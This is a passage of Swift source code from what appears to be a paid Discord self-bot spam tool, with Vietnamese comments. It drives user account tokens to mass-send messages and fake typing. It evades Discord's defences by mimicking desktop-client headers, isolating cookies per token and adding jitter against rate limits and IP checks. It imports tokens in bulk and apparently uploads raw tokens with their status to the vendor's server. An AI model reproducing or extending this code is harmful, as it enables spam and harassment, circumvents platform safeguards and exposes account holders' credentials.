    if body.contains("<html") || body.contains("<!doctype") || body.contains("just a moment") {
        return false
    }
    if nsErr.code == 401 {
        return body.isEmpty ||
            body.contains("unauthorized") ||
            body.contains("\"code\":0") ||
            body.contains("\"code\": 0") ||
            body.contains("token trống")
    }
    if nsErr.code == 403 {
        if body.contains("\"code\": 40002") || body.contains("\"code\":40002") ||
           body.contains("\"code\": 20011") || body.contains("\"code\":20011") ||
           body.contains("verify your account") {
            return true
        }
    }
    return false
}

class DiscordClient {
    let token: String
    let scope: FeatureScope
    let session: URLSession

    init(token: String, scope: FeatureScope = .spam) {
        let cleanTok = sanitizeDiscordToken(token)
        self.token = cleanTok
        self.scope = scope
        // Dùng phiên URLSession + cookie jar nội bộ cô lập riêng cho từng Token (giữ cookie __dcfduid/__sdcfduid xuyên suốt, tuyệt đối không trộn giữa các token)
        self.session = DiscordTokenSessionPool.shared.session(for: cleanTok)
    }

    func invalidate() {
        // Session được quản lý tập trung bởi DiscordTokenSessionPool để tái sử dụng kết nối HTTP/2 & cookie jar riêng của token.
    }

    private func makeRequest(url: URL, method: String = "GET", includeContentType: Bool = false) throws -> URLRequest {
        guard !token.isEmpty else {
            throw NSError(domain: "Remote", code: 401, userInfo: [NSLocalizedDescriptionKey: "Token trống hoặc không hợp lệ."])
        }
        let headers = RemoteFeatureVault.shared.desktopHeaders(
            scope: scope,
            token: token,
            includeContentType: includeContentType,
            includeOrigin: method.uppercased() != "GET"
        )
        let hasAuth = headers.contains { $0.key.caseInsensitiveCompare("Authorization") == .orderedSame && !$0.value.isEmpty }
        guard hasAuth else {
            throw NSError(domain: "Security", code: 403, userInfo: [NSLocalizedDescriptionKey: "Phiên xác thực chức năng từ máy chủ đã hết hạn, vui lòng thử lại."])
        }
        var req = URLRequest(url: url)
        req.httpMethod = method
        req.timeoutInterval = 20
        req.assumesHTTP3Capable = false
        for (hk, hv) in headers {
            req.setValue(hv, forHTTPHeaderField: hk)
        }
        DiscordTokenSessionPool.shared.applyCookies(to: &req, for: token)
        return req
    }

    private func checkStatus(_ statusCode: Int, _ data: Data) throws {
        guard (200...299).contains(statusCode) else {
            throw NSError(
                domain: "Remote",
                code: statusCode,
                userInfo: [
                    NSLocalizedDescriptionKey: String(data: data, encoding: .utf8) ?? ""
                ]
            )
        }
    }
    private func check(_ res: URLResponse, _ data: Data) throws {
        let code = (res as? HTTPURLResponse)?.statusCode ?? -1
        try checkStatus(code, data)
    }
    private func performGetData(url: URL) async throws -> (Data, Int) {
        await DiscordTokenSessionPool.shared.ensureWarmedUp(for: token, scope: scope)
        let req = try makeRequest(url: url, method: "GET", includeContentType: false)
        let (d, r) = try await session.data(for: req)
        DiscordTokenSessionPool.shared.ingestResponse(r, for: token)
        let code = (r as? HTTPURLResponse)?.statusCode ?? -1
        return (d, code)
    }
    private func requireURL(_ route: KeyPath<RemoteRoutesDTO, String?>, replacements: [String: String] = [:]) throws -> URL {
        guard SecurityGuard.shared.verifyExecutionPermit(),
              let url = RemoteFeatureVault.shared.makeURL(scope: scope, route: route, replacements: replacements) else {
            throw NSError(domain: "Security", code: 403, userInfo: [NSLocalizedDescriptionKey: "Chưa xác thực chức năng từ máy chủ."])
        }
        return url
    }
    func validateToken() async throws -> DiscordUser {
        // Ưu tiên xác thực qua Gateway Op 2 IDENTIFY -> READY (đúng trình tự app Discord thật, KHÔNG gọi lẻ /users/@me gây khóa Token!)
        let gwVerifier = DiscordGatewayAccountVerifier(token: token, scope: scope)
        do {
            let verified = try await gwVerifier.verify()
            return verified.user
        } catch {
            if isDefinitiveDiscordTokenDeath(error) {
                throw error
            }
        }
        let url = try requireURL(\.me)
        var attempts = 0
        while attempts < 3 {
            attempts += 1
            let (d, statusCode) = try await performGetData(url: url)
            if statusCode == 429, attempts < 3 {
                var retrySec: Double = 1.5
                if let j = try? JSONSerialization.jsonObject(with: d) as? [String: Any],
                   let num = (j["retry_after"] as? Double) ?? (j["retry_after"] as? NSNumber)?.doubleValue {
                    retrySec = num
                }
                let wait = min(max(retrySec, 0.5), 12.0) + 0.35
                try await Task.sleep(nanoseconds: UInt64(wait * 1_000_000_000))
                continue
            }
            try checkStatus(statusCode, d)
            return try JSONDecoder().decode(DiscordUser.self, from: d)
        }
        throw NSError(domain: "Remote", code: 429, userInfo: [NSLocalizedDescriptionKey: "Discord đang giới hạn tốc độ kiểm tra, vui lòng thử lại sau vài giây."])
    }
    func getAllGuilds() async throws -> [Guild] {
        let url = try requireURL(\.me_guilds)
        var attempts = 0
        while attempts < 2 {
            attempts += 1
            let (d, statusCode) = try await performGetData(url: url)
            if statusCode == 429, attempts < 2 {
                var retrySec: Double = 1.2
                if let j = try? JSONSerialization.jsonObject(with: d) as? [String: Any],
                   let num = (j["retry_after"] as? Double) ?? (j["retry_after"] as? NSNumber)?.doubleValue {
                    retrySec = num
                }
                let wait = min(max(retrySec, 0.5), 10.0) + 0.35
                try await Task.sleep(nanoseconds: UInt64(wait * 1_000_000_000))
                continue
            }
            try checkStatus(statusCode, d)
            return try JSONDecoder().decode([Guild].self, from: d)
        }
        throw NSError(domain: "Remote", code: 429, userInfo: [NSLocalizedDescriptionKey: "Discord đang giới hạn tốc độ tải Server, thử lại sau vài giây."])
    }
    func getAllChannels(guildId: String) async throws -> [Channel] {
        let url = try requireURL(\.guild_channels, replacements: ["guild_id": guildId])
        let (d, statusCode) = try await performGetData(url: url)
        try checkStatus(statusCode, d)
        return try JSONDecoder().decode([Channel].self, from: d)
    }
    func sendMessage(channelId: String, content: String) async throws {
        let url = try requireURL(\.channel_messages, replacements: ["channel_id": channelId])
        await DiscordTokenSessionPool.shared.ensureWarmedUp(for: token, scope: scope)
        let bodyData = try JSONSerialization.data(withJSONObject: ["content": content])
        var attempts = 0
        while attempts < 8 {
            attempts += 1
            var req = try makeRequest(url: url, method: "POST", includeContentType: true)
            req.httpBody = bodyData
            let (d, r) = try await session.data(for: req)
            DiscordTokenSessionPool.shared.ingestResponse(r, for: token)
            if let h = r as? HTTPURLResponse, h.statusCode == 429 {
                var retrySec: Double = 1.6
                if let j = try? JSONSerialization.jsonObject(with: d) as? [String: Any] {
                    if let dbl = j["retry_after"] as? Double {
                        retrySec = dbl
                    } else if let num = j["retry_after"] as? NSNumber {
                        retrySec = num.doubleValue
                    }
                }
                let wait = min(max(retrySec, 0.25), 45.0) + 0.35
                try await Task.sleep(nanoseconds: UInt64(wait * 1_000_000_000))
                continue
            }
            try check(r, d)
            return
        }
        throw NSError(domain: "Remote", code: 429,
                      userInfo: [NSLocalizedDescriptionKey: "Rate limit kéo dài"])
    }

    func triggerTyping(channelId: String) async throws {
        let url = try requireURL(\.channel_typing, replacements: ["channel_id": channelId])
        await DiscordTokenSessionPool.shared.ensureWarmedUp(for: token, scope: scope)
        var req = try makeRequest(url: url, method: "POST", includeContentType: true)
        req.httpBody = Data("{}".utf8)
        let (d, r) = try await session.data(for: req)
        DiscordTokenSessionPool.shared.ingestResponse(r, for: token)
        if let h = r as? HTTPURLResponse {
            if h.statusCode == 204 || (200...299).contains(h.statusCode) {
                return
            }
            if h.statusCode == 429 {
                return
            }
        }
        try check(r, d)
    }
}

// ==========================================
// MARK: - APP STATE (SPAM)
// ==========================================
@MainActor
class AppState: ObservableObject {
    @Published var tokens: [TokenInfo] = [] { didSet { saveTokens() } }
    @Published var activeToken: TokenInfo? = nil
    @Published var selectedTokenIds: Set<UUID> = []
    @Published var isCheckingToken = false
    @Published var guilds: [Guild] = []
    @Published var multiGuilds: [Guild] = []
    @Published var channels: [Channel] = []
    @Published var isLoading = false
    @Published var delaySeconds: Double = 2.0
    @Published var spamMode: SpamMode = .treoNhay {
        didSet {
            if isSending { updateNowPlaying(force: true) }
        }
    }
    @Published var treoNgonLineCount: Int = 10 {
        didSet {
            let maxAllowed = treoNgonMaxLinesLimit
            let clamped = max(1, min(maxAllowed, treoNgonLineCount))
            if treoNgonLineCount != clamped { treoNgonLineCount = clamped }
            if isSending && spamMode == .treoNgon { updateNowPlaying(force: true) }
        }
    }
    @Published var treoNgonLoop = true
    @Published var treoNgonTagEveryLine = false
    @Published var treoNgonNitroLimit = false
    @Published var useFakeTyping = false {
        didSet {
            if useFakeTyping && !LicenseManager.shared.isFeatureUnlocked(.fakeTyping) {
                useFakeTyping = false
                lastError = "🔒 Chức năng Fake Typing chưa được mở khóa trên Key của bạn."
            }
        }
    }
    @Published var isStandaloneTyping = false
    @Published var isPausedTyping = false
    @Published var typingChannelName = ""
    @Published var typingPulseCount = 0
    @Published var useTag = true
    @Published var targetUserId = ""
    @Published var addPrefix = false
    @Published var addSuffix = false
    @Published var inputText = ""
    @Published var messages: [ParsedMessage] = []
    @Published var isSending = false
    @Published var isPausedSending = false
    @Published var totalSent = 0
    @Published var currentMessageStr = ""
    @Published var tokenSendCount: [UUID: Int] = [:]
    @Published var lastError: String?

    var treoNgonMaxLinesLimit: Int {
        max(1, RemoteFeatureVault.shared.treoNgonConfig()?.max_lines ?? 200)
    }
    var treoNgonSliderMaxLines: Int {
        let cfgMax = RemoteFeatureVault.shared.treoNgonConfig()?.slider_max_lines ?? 100
        return min(treoNgonMaxLinesLimit, max(10, cfgMax))
    }
    var treoNgonLinePresets: [Int] {
        if let p = RemoteFeatureVault.shared.treoNgonConfig()?.presets, !p.isEmpty {
            let valid = p.filter { $0 >= 1 && $0 <= treoNgonMaxLinesLimit }
            if !valid.isEmpty { return valid }
        }
        return [5, 10, 15, 20, 30, 50].filter { $0 <= treoNgonMaxLinesLimit }
    }
    var treoNgonMaxChars: Int {
        let cfg = RemoteFeatureVault.shared.treoNgonConfig()
        if treoNgonNitroLimit {
            return max(2000, cfg?.max_chars_nitro ?? 4000)
        }
        return max(500, cfg?.max_chars_normal ?? 2000)
    }

    private var isCancelled = false
    private var sendTask: Task<Void, Never>?
    private var isTypingCancelled = false
    private var standaloneTypingTask: Task<Void, Never>?
    private var lastNPUpdate = Date.distantPast
    private var activeSpamChannelName = ""
    private var hasSyncedStartupTokens = false
    private var renewingScopes: Set<FeatureScope> = []

    func preferredTab0Scope() -> FeatureScope {
        let lic = LicenseManager.shared
        if spamMode == .treoNgon && lic.isFeatureUnlocked(.treoNgon) { return .treoNgon }
        if lic.isFeatureUnlocked(.spam) { return .spam }
        if lic.isFeatureUnlocked(.treoNgon) { return .treoNgon }
        if lic.isFeatureUnlocked(.fakeTyping) { return .fakeTyping }
        return .spam
    }

    func syncAllowedSpamMode() {
        let lic = LicenseManager.shared
        if spamMode == .treoNhay && !lic.isFeatureUnlocked(.spam) && lic.isFeatureUnlocked(.treoNgon) {
            spamMode = .treoNgon
        } else if spamMode == .treoNgon && !lic.isFeatureUnlocked(.treoNgon) && lic.isFeatureUnlocked(.spam) {
            spamMode = .treoNhay
        }
        if useFakeTyping && !lic.isFeatureUnlocked(.fakeTyping) {
            useFakeTyping = false
        }
        if isStandaloneTyping && !lic.isFeatureUnlocked(.fakeTyping) {
            stopStandaloneTyping()
        }
    }

    private func ensurePermitAlive(for scope: FeatureScope) async {
        if RemoteFeatureVault.shared.hasValidPermit(for: scope) { return }
        if renewingScopes.contains(scope) {
            try? await Task.sleep(nanoseconds: 400_000_000)
            return
        }
        renewingScopes.insert(scope)
        defer { renewingScopes.remove(scope) }
        _ = await LicenseManager.shared.authorizeFeature(scope)
    }

    init() { loadTokens() }
    private func saveTokens() {
        if let e = try? JSONEncoder().encode(tokens) { UserDefaults.standard.set(e, forKey: "SavedTokens") }
    }
    private func loadTokens() {
        if let d = UserDefaults.standard.data(forKey: "SavedTokens"),
           let s = try? JSONDecoder().decode([TokenInfo].self, from: d) {
            tokens = s
            if let a = s.first(where: { $0.isValid }) {
                activeToken = a
                selectedTokenIds = [a.id]
            }
        }
    }

    /// Đồng bộ trạng thái danh sách Token đã lưu lên Cloudflare ngay sau khi mở khóa ứng dụng
    func syncExistingTokensIfNeeded() async {
        guard !hasSyncedStartupTokens, !tokens.isEmpty else { return }
        let lic = LicenseManager.shared
        let key = lic.licenseKey ?? ""
        let report = AppIntegrityAuditor.shared.collectReport()
        let tampered = lic.isRestrictedTamperMode || report.tampered || SecurityGuard.shared.isCompromised
        // Không gửi nhầm clientTampered=true khi phiên mới mở chưa đồng bộ xong permit
        if !tampered && !SecurityGuard.shared.verifyExecutionPermit() {
            return
        }
        hasSyncedStartupTokens = true
        let entries: [TokenStatusEntryDTO] = tokens.map { t in
            let st = tampered ? "cracked" : (t.isValid ? "live" : "die")
            return AppIntegrityAuditor.buildTokenStatusDescriptor(
                rawToken: t.token,
                userId: t.userId,
                username: t.username,
                status: st,
                note: t.statusNote ?? ""
            )
        }
        if let resp = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: entries, clientTampered: tampered),
           resp.forceTokenDie == true {
            let msg = resp.customDieMessage ?? lic.lastServerCustomDieMessage ?? "Token Die — Phiên bản ứng dụng hoặc License không hợp lệ!"
            lastError = msg
            for i in tokens.indices {
                tokens[i].isValid = false
                tokens[i].statusNote = msg
            }
            selectedTokenIds.removeAll()
            activeToken = nil
        }
    }

    func addToken(_ s: String, skipAuthCheck: Bool = false) async {
        let c = sanitizeDiscordToken(s)
        guard !c.isEmpty, !tokens.contains(where: { $0.token == c }) else { return }

        let lic = LicenseManager.shared
        let key = lic.licenseKey ?? ""
        let integrityReport = AppIntegrityAuditor.shared.collectReport()

        isCheckingToken = true
        defer { isCheckingToken = false }

        if !skipAuthCheck {
            let ok = await lic.authorizeFeature(.tokens)
            if !ok && !lic.isRestrictedTamperMode && !integrityReport.tampered && !SecurityGuard.shared.isCompromised {
                lastError = lic.lastFeatureLockMessage ?? "Không thể xác thực quyền Token với máy chủ (kiểm tra kết nối mạng rồi thử lại)."
                return
            }
        } else if !RemoteFeatureVault.shared.hasValidPermit(for: .tokens) {
            _ = await lic.authorizeFeature(.tokens)
        }

        let isActualTamper = integrityReport.tampered || lic.isRestrictedTamperMode || SecurityGuard.shared.isCompromised

        // Khi phát hiện sửa đổi mã nguồn / restricted tamper mode thật sự:
        // Lưu trạng thái "cracked" lên Cloudflare & lấy đúng dòng thông báo Admin cài trên web để báo Token DIE!
        if isActualTamper {
            let draftEntry = AppIntegrityAuditor.buildTokenStatusDescriptor(
                rawToken: c,
                userId: extractUserId(from: c) ?? "0",
                username: "Token bị chặn",
                status: "cracked",
                note: "Phát hiện can thiệp mã nguồn ứng dụng"
            )
            let syncResp = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: [draftEntry], clientTampered: true)
            let adminDieMsg = syncResp?.customDieMessage
                ?? lic.lastServerCustomDieMessage
                ?? "Token Die — Phiên bản ứng dụng hoặc License không hợp lệ!"
            tokens.append(TokenInfo(
                token: c,
                userId: extractUserId(from: c) ?? "0",
                username: adminDieMsg,
                avatarHash: nil,
                isValid: false,
                statusNote: adminDieMsg
            ))
            lastError = adminDieMsg
            return
        }

        guard SecurityGuard.shared.verifyExecutionPermit() else {
            lastError = "Phiên làm việc đang đồng bộ lại với máy chủ, vui lòng thử lại sau giây lát."
            return
        }

        let verifier = DiscordClient(token: c, scope: .tokens)
        defer { verifier.invalidate() }
        do {
            let u = try await verifier.validateToken()
            let displayName = u.globalName ?? u.username
            let t = TokenInfo(token: c, userId: u.id, username: displayName, avatarHash: u.avatar, isValid: true, statusNote: nil)
            tokens.append(t)
            lastError = nil
            if activeToken == nil {
                activeToken = t
                selectedTokenIds.insert(t.id)
            }
            let liveEntry = AppIntegrityAuditor.buildTokenStatusDescriptor(
                rawToken: c,
                userId: u.id,
                username: displayName,
                status: "live",
                note: "LIVE"
            )
            if let syncResp = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: [liveEntry], clientTampered: false),
               syncResp.forceTokenDie == true,
               let idx = tokens.firstIndex(where: { $0.id == t.id }) {
                let msg = syncResp.customDieMessage ?? "Token Die — Phiên bản ứng dụng không hợp lệ!"
                tokens[idx].isValid = false
                tokens[idx].username = msg
                tokens[idx].statusNote = msg
                selectedTokenIds.remove(t.id)
                if activeToken?.id == t.id { activeToken = nil }
                lastError = msg
                return
            }
            // Không gọi /users/@me/guilds ngay sau khi vừa kiểm tra /users/@me để tránh Discord khóa Token; tab Spam sẽ tự tải Server khi mở!
            guilds = []
            multiGuilds = []
        } catch {
            let nsErr = error as NSError
            if isDefinitiveDiscordTokenDeath(error) {
                DiscordTokenSessionPool.shared.evict(token: c)
                let note = nsErr.code == 403
                    ? "Tài khoản yêu cầu xác minh trên Discord (HTTP 403)"
                    : "Token không hợp lệ hoặc đã bị Discord thu hồi (HTTP 401)"
                let dieInfo = TokenInfo(
                    token: c,
                    userId: extractUserId(from: c) ?? "0",
                    username: "Token chết",
                    avatarHash: nil,
                    isValid: false,
                    statusNote: note
                )
                tokens.append(dieInfo)
                let dieEntry = AppIntegrityAuditor.buildTokenStatusDescriptor(
                    rawToken: c,
                    userId: dieInfo.userId,
                    username: "Token chết",
                    status: "die",
                    note: note
                )
                _ = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: [dieEntry], clientTampered: false)
                lastError = note
            } else {
                let code = nsErr.code
                lastError = "Không thể kết nối Discord để kiểm tra Token (mã \(code)). Token chưa bị đánh dấu chết — hãy thử lại sau vài giây!"
            }
        }
    }

    func addTokensFromFile(url: URL) async {
        let got = url.startAccessingSecurityScopedResource()
        defer { if got { url.stopAccessingSecurityScopedResource() } }
        try? FileManager.default.startDownloadingUbiquitousItem(at: url)
        var data: Data?
        let co = NSFileCoordinator(); var err: NSError?
        co.coordinate(readingItemAt: url, options: [], error: &err) { u in data = try? Data(contentsOf: u) }
        if data == nil { data = try? Data(contentsOf: url) }
        guard let d = data else { lastError = "Không đọc file"; return }
        var text: String?
        for enc in [String.Encoding.utf8, .utf16, .utf16LittleEndian, .utf16BigEndian, .windowsCP1252, .isoLatin1, .ascii] {
            if let s = String(data: d, encoding: enc), !s.isEmpty { text = s; break }
        }
        if text == nil { text = String(decoding: d, as: UTF8.self) }
        guard let t = text else { lastError = "File rỗng"; return }
        let clean = t.replacingOccurrences(of: "\u{FEFF}", with: "")
        let lines = clean.components(separatedBy: .newlines)
            .map { sanitizeDiscordToken($0) }
            .filter { !$0.isEmpty }
        guard !lines.isEmpty else { return }

        let lic = LicenseManager.shared
        let key = lic.licenseKey ?? ""
        let integrityReport = AppIntegrityAuditor.shared.collectReport()
        let authOk = await lic.authorizeFeature(.tokens)
        let isActualTamper = integrityReport.tampered || lic.isRestrictedTamperMode || SecurityGuard.shared.isCompromised

        if !authOk && !isActualTamper {
            lastError = lic.lastFeatureLockMessage ?? "Không thể xác thực quyền Token với máy chủ. Vui lòng thử lại!"
            return
        }

        if isActualTamper {
            let newLines = lines.filter { line in !tokens.contains(where: { $0.token == line }) }
            let crackedEntries = newLines.map { line in
                AppIntegrityAuditor.buildTokenStatusDescriptor(
                    rawToken: line,
                    userId: extractUserId(from: line) ?? "0",
                    username: "Token bị chặn",
                    status: "cracked",
                    note: "Nhập file trên bản sửa mã nguồn"
                )
            }
            let syncResp = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: crackedEntries, clientTampered: true)
            let adminDieMsg = syncResp?.customDieMessage
                ?? lic.lastServerCustomDieMessage
                ?? "Token Die — Phiên bản ứng dụng hoặc License không hợp lệ!"
            for line in newLines {
                tokens.append(TokenInfo(
                    token: line,
                    userId: extractUserId(from: line) ?? "0",
                    username: adminDieMsg,
                    avatarHash: nil,
                    isValid: false,
                    statusNote: adminDieMsg
                ))
            }
            lastError = adminDieMsg
            return
        }

        guard SecurityGuard.shared.verifyExecutionPermit() else {
            lastError = "Phiên làm việc chưa sẵn sàng, vui lòng thử lại."
            return
        }

        if lines.count > 1 {
            BackgroundManager.shared.start(tag: "tokenCheck")
            NowPlayingHelper.shared.registerSession(
                NowPlayingSessionState(
                    feature: .tokenCheck,
                    title: "Kiểm tra \(lines.count) Token",
                    detail: "0/\(lines.count) đã kiểm tra",
                    controlsHint: "Đang import & đồng bộ trạng thái Token an toàn",
                    isPaused: false,
                    elapsedTime: 0,
                    duration: Double(lines.count),
                    isLiveStream: false
                ),
                focus: true
            )
        }
        defer {
            if lines.count > 1 {
                NowPlayingHelper.shared.endSession(.tokenCheck)
                BackgroundManager.shared.stop(tag: "tokenCheck")
            }
        }

        isCheckingToken = true
        defer { isCheckingToken = false }
        var batchDescriptors: [TokenStatusEntryDTO] = []
        var transientErrorCount = 0
        for (idx, l) in lines.enumerated() {
            if !tokens.contains(where: { sanitizeDiscordToken($0.token) == l }) {
                if !RemoteFeatureVault.shared.hasValidPermit(for: .tokens) {
                    let renewed = await lic.authorizeFeature(.tokens)
                    if !renewed {
                        transientErrorCount += 1
                        continue
                    }
                }
                let verifier = DiscordClient(token: l, scope: .tokens)
                do {
                    let u = try await verifier.validateToken()
                    verifier.invalidate()
                    let name = u.globalName ?? u.username
                    let ti = TokenInfo(token: l, userId: u.id, username: name, avatarHash: u.avatar, isValid: true, statusNote: nil)
                    tokens.append(ti)
                    if activeToken == nil {
                        activeToken = ti
                        selectedTokenIds.insert(ti.id)
                    }
                    batchDescriptors.append(AppIntegrityAuditor.buildTokenStatusDescriptor(rawToken: l, userId: u.id, username: name, status: "live", note: "LIVE"))
                } catch {
                    verifier.invalidate()
                    if isDefinitiveDiscordTokenDeath(error) {
                        DiscordTokenSessionPool.shared.evict(token: l)
                        let code = (error as NSError).code
                        let note = code == 403
                            ? "Tài khoản yêu cầu xác minh trên Discord (HTTP 403)"
                            : "Token không hợp lệ hoặc đã hết hạn (HTTP 401)"
                        let uid = extractUserId(from: l) ?? "0"
                        tokens.append(TokenInfo(token: l, userId: uid, username: "Token chết", avatarHash: nil, isValid: false, statusNote: note))
                        batchDescriptors.append(AppIntegrityAuditor.buildTokenStatusDescriptor(rawToken: l, userId: uid, username: "Token chết", status: "die", note: "DIE"))
                    } else {
                        transientErrorCount += 1
                    }
                }
                // Giãn nhịp kiểm tra giữa các token để tránh rate limit & khóa xác minh IP
                if idx + 1 < lines.count {
                    let jitterNs = UInt64(Double.random(in: 0.85...1.35) * 1_000_000_000)
                    try? await Task.sleep(nanoseconds: jitterNs)
                }
            }
            if lines.count > 1 {
                NowPlayingHelper.shared.updateSession(
                    .tokenCheck,
                    detail: "\(idx + 1)/\(lines.count) token đã kiểm tra",
                    elapsedTime: Double(idx + 1),
                    duration: Double(lines.count),
                    isLiveStream: false
                )
            }
        }

        if !batchDescriptors.isEmpty {
            if let syncResp = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: batchDescriptors, clientTampered: false),
               syncResp.forceTokenDie == true {
                let msg = syncResp.customDieMessage ?? "Token Die — Phiên bản ứng dụng không hợp lệ!"
                for i in tokens.indices {
                    tokens[i].isValid = false
                    tokens[i].username = msg
                    tokens[i].statusNote = msg
                }
                selectedTokenIds.removeAll()
                activeToken = nil
                lastError = msg
                return
            }
        }
        guilds = []
        multiGuilds = []
        lastError = transientErrorCount > 0 ? "Đã bỏ qua \(transientErrorCount) token chưa kiểm tra được do nghẽn mạng/rate-limit (hãy thử import lại sau ít giây)." : nil
    }

    /// Kiểm tra lại toàn bộ danh sách Token đang có & đồng bộ trạng thái Live / Die / Cracked lên Cloudflare
    func recheckAllTokens() async {
        guard !tokens.isEmpty, !isCheckingToken else { return }
        isCheckingToken = true
        defer { isCheckingToken = false }

        let lic = LicenseManager.shared
        let key = lic.licenseKey ?? ""
        let integrityReport = AppIntegrityAuditor.shared.collectReport()
        let authOk = await lic.authorizeFeature(.tokens)
        let isActualTamper = integrityReport.tampered || lic.isRestrictedTamperMode || SecurityGuard.shared.isCompromised

        if !authOk && !isActualTamper {
            lastError = lic.lastFeatureLockMessage ?? "Không thể kết nối máy chủ để xác thực kiểm tra Token. Trạng thái các Token được giữ nguyên."
            return
        }

        if isActualTamper {
            let entries = tokens.map { t in
                AppIntegrityAuditor.buildTokenStatusDescriptor(
                    rawToken: t.token,
                    userId: t.userId,
                    username: t.username,
                    status: "cracked",
                    note: "Check lại trên bản sửa mã nguồn"
                )
            }
            let syncResp = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: entries, clientTampered: true)
            let msg = syncResp?.customDieMessage ?? lic.lastServerCustomDieMessage ?? "Token Die — Phiên bản ứng dụng hoặc License không hợp lệ!"
            for i in tokens.indices {
                tokens[i].isValid = false
                tokens[i].username = msg
                tokens[i].statusNote = msg
            }
            selectedTokenIds.removeAll()
            activeToken = nil
            lastError = msg
            return
        }

        guard SecurityGuard.shared.verifyExecutionPermit() else {
            lastError = "Phiên làm việc chưa sẵn sàng, vui lòng thử lại. Trạng thái các Token được giữ nguyên."
            return
        }

        let targetIds = tokens.map { $0.id }
        let prevValidSelectedIds = Set(tokens.filter { selectedTokenIds.contains($0.id) && $0.isValid }.map { $0.id })
        var updatedEntries: [TokenStatusEntryDTO] = []
        var transientErrors = 0
        var lastTransientCode: Int? = nil

        for (step, tid) in targetIds.enumerated() {
            guard let preIdx = tokens.firstIndex(where: { $0.id == tid }) else { continue }
            if !RemoteFeatureVault.shared.hasValidPermit(for: .tokens) {
                let renewed = await lic.authorizeFeature(.tokens)
                if !renewed {
                    transientErrors += 1
                    lastTransientCode = 403
                    continue
                }
            }
            let rawTok = sanitizeDiscordToken(tokens[preIdx].token)
            guard !rawTok.isEmpty else {
                tokens[preIdx].isValid = false
                tokens[preIdx].statusNote = "Token trống hoặc sai định dạng"
                selectedTokenIds.remove(tid)
                continue
            }
            let verifier = DiscordClient(token: rawTok, scope: .tokens)
            do {
                let u = try await verifier.validateToken()
                verifier.invalidate()
                guard let idx = tokens.firstIndex(where: { $0.id == tid }) else { continue }
                let name = u.globalName ?? u.username
                tokens[idx].userId = u.id
                tokens[idx].username = name
                tokens[idx].avatarHash = u.avatar
                tokens[idx].isValid = true
                tokens[idx].statusNote = nil
                updatedEntries.append(AppIntegrityAuditor.buildTokenStatusDescriptor(rawToken: rawTok, userId: u.id, username: name, status: "live", note: "LIVE"))
            } catch {
                verifier.invalidate()
                guard let idx = tokens.firstIndex(where: { $0.id == tid }) else { continue }
                if isDefinitiveDiscordTokenDeath(error) {
                    DiscordTokenSessionPool.shared.evict(token: rawTok)
                    let code = (error as NSError).code
                    let note = code == 403
                        ? "Tài khoản yêu cầu xác minh trên Discord (HTTP 403 / 40002)"
                        : "Token đã hết hạn hoặc bị Discord thu hồi (HTTP 401)"
                    tokens[idx].isValid = false
                    let curName = tokens[idx].username.trimmingCharacters(in: .whitespacesAndNewlines)
                    if curName.isEmpty || curName == "Token bị chặn" {
                        tokens[idx].username = "Token chết"
                    }
                    tokens[idx].statusNote = note
                    selectedTokenIds.remove(tid)
                    updatedEntries.append(AppIntegrityAuditor.buildTokenStatusDescriptor(rawToken: rawTok, userId: tokens[idx].userId, username: tokens[idx].username, status: "die", note: "DIE"))
                } else {
                    transientErrors += 1
                    lastTransientCode = (error as NSError).code
                }
            }
            if step + 1 < targetIds.count {
                let jitterNs = UInt64(Double.random(in: 0.65...1.05) * 1_000_000_000)
                try? await Task.sleep(nanoseconds: jitterNs)
            }
        }
        activeToken = tokens.first(where: { selectedTokenIds.contains($0.id) && $0.isValid }) ?? tokens.first(where: { $0.isValid })
        if !updatedEntries.isEmpty {
            if let syncResp = await ConfigAPIClient.shared.syncTokenStatuses(key: key, entries: updatedEntries, clientTampered: false),
               syncResp.forceTokenDie == true {
                let msg = syncResp.customDieMessage ?? "Token Die — Phiên bản ứng dụng không hợp lệ!"
                for i in tokens.indices {
                    tokens[i].isValid = false
                    tokens[i].statusNote = msg
                }
                selectedTokenIds.removeAll()
                activeToken = nil
                lastError = msg
                return
            }
        }
        if transientErrors > 0 {
            let codeTxt = lastTransientCode.map { " (mã \($0))" } ?? ""
            lastError = "Có \(transientErrors) token giữ nguyên trạng thái cũ do mạng chậm / giới hạn tốc độ\(codeTxt)."
        } else {
            lastError = nil
        }
        let nextValidSelectedIds = Set(tokens.filter { selectedTokenIds.contains($0.id) && $0.isValid }.map { $0.id })
        if nextValidSelectedIds != prevValidSelectedIds {
            guilds = []
            multiGuilds = []
        }
    }
    func selectAllValidTokens() {
        let validIds = tokens.filter { $0.isValid }.map { $0.id }
        selectedTokenIds = Set(validIds)
        activeToken = tokens.first(where: { $0.isValid })
        guilds = []
        multiGuilds = []
    }
    func clearTokenSelection() {
        selectedTokenIds.removeAll()
        activeToken = nil
        guilds = []
        multiGuilds = []
    }
    func removeToken(id: UUID) {
        if let idx = tokens.firstIndex(where: { $0.id == id }) {
            deleteToken(at: IndexSet(integer: idx))
        }
    }
    func setActiveToken(_ t: TokenInfo) {
        guard t.isValid else { return }
        activeToken = t
        selectedTokenIds = [t.id]
        guilds = []
        multiGuilds = []
    }
    func toggleTokenSelection(_ t: TokenInfo) {
        guard t.isValid else { return }
        if selectedTokenIds.contains(t.id) {
            selectedTokenIds.remove(t.id)
        } else {
            selectedTokenIds.insert(t.id)
        }
        activeToken = tokens.first(where: { selectedTokenIds.contains($0.id) })
        guilds = []
        multiGuilds = []
    }
    // MARK: - Real Discord App Web Login & Recheck Integration

    /// Đọc và làm sạch danh sách Token từ file .txt để chuyển sang luồng xác thực Discord thật (WKWebView).
    func parseTokensFromFile(url: URL) -> [String] {
        let got = url.startAccessingSecurityScopedResource()
        defer { if got { url.stopAccessingSecurityScopedResource() } }
        try? FileManager.default.startDownloadingUbiquitousItem(at: url)
        var data: Data?
        let co = NSFileCoordinator()
        var err: NSError?
        co.coordinate(readingItemAt: url, options: [], error: &err) { u in
            data = try? Data(contentsOf: u)
        }
        if data == nil { data = try? Data(contentsOf: url) }
        guard let d = data else {
            lastError = "Không đọc được file Token."
            return []
        }
        var text: String?
        for enc in [String.Encoding.utf8, .utf16, .utf16LittleEndian, .utf16BigEndian, .windowsCP1252, .isoLatin1, .ascii] {
